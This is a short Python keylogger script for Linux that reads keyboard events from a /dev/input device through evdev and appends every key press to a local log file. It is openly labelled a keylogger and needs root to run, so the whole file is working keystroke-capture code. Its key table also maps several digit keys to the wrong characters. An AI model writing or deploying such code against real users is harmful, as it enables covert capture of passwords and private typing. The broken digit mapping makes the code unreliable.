#!/usr/bin/env python3

from evdev import InputDevice, categorize, ecodes
import sys

# --- Configuration ---
# 1. You MUST find the correct device file for your keyboard.
# 2. To find it, run this command in a new terminal:
#    cat /proc/bus/input/devices | grep -E 'Handlers|Name='
# 3. Look for the entry with 'Handlers=kbd eventX' and update the path below.
KEYBOARD_DEVICE = '/dev/input/event0' # <-- CHECK AND CHANGE THIS
LOG_FILE = 'keyfile.txt' # Changed log file name as requested
# ---------------------

try:
    # 1. Open the device file
    dev = InputDevice(KEYBOARD_DEVICE)
    print(f"[*] Starting keylogger on: {dev.path} ({dev.name})")
    print(f"[*] Logging keystrokes to: {LOG_FILE}")
    print("Press Ctrl+C to stop.")
    
    # Simple mapping for common keys
    key_map = {
        2: '1', 3: '2', 4: '3', 5: '4', 6: '5', 7: '7', 8: '8', 9: '9', 
        10: '0', 11: '0', 16: 'q', 17: 'w', 18: 'e', 19: 'r', 20: 't', 
        21: 'y', 22: 'u', 23: 'i', 24: 'o', 25: 'p', 30: 'a', 31: 's', 
        32: 'd', 33: 'f', 34: 'g', 35: 'h', 36: 'j', 37: 'k', 38: 'l', 
        44: 'z', 45: 'x', 46: 'c', 47: 'v', 48: 'b', 49: 'n', 50: 'm',
        57: ' ', 28: '[ENTER]\n', 42: '[SHIFT]', 54: '[SHIFT]', 15: '[TAB]', 
        14: '[BACKSPACE]', 
        # Added a few more common keys for better logging
    }

    with open(LOG_FILE, 'a') as f:
        # 2. Loop and read events
        for event in dev.read_loop():
            # Check if the event is a Key press event (EV_KEY)
            if event.type == ecodes.EV_KEY:
                data = categorize(event)
                # Check if the key was pressed down (value = 1)
                if data.keystate == data.key_down:
                    key_code = data.scancode
                    
                    # 3. Translate and log
                    # The get method returns the character, or the keycode if not found
                    key_char = key_map.get(key_code, f'[Key_{data.keycode}]')
                    
                    f.write(key_char)
                    f.flush() # Ensure the keystroke is written immediately to disk
                    
                    # Also print to standard output (terminal)
                    sys.stdout.write(key_char.replace('\n', '')) 
                    sys.stdout.flush()

except FileNotFoundError:
    print(f"\n[!] Error: Device file {KEYBOARD_DEVICE} not found or permission denied.")
    print("[!] Check the KEYBOARD_DEVICE path. You must run this script with 'sudo'.")
except PermissionError:
    print(f"\n[!] Permission Error: You must run this script with 'sudo'.")
except KeyboardInterrupt:
    print("\n[+] Keylogger stopped.")
except Exception as e:
    print(f"\n[!] An unexpected error occurred: {e}")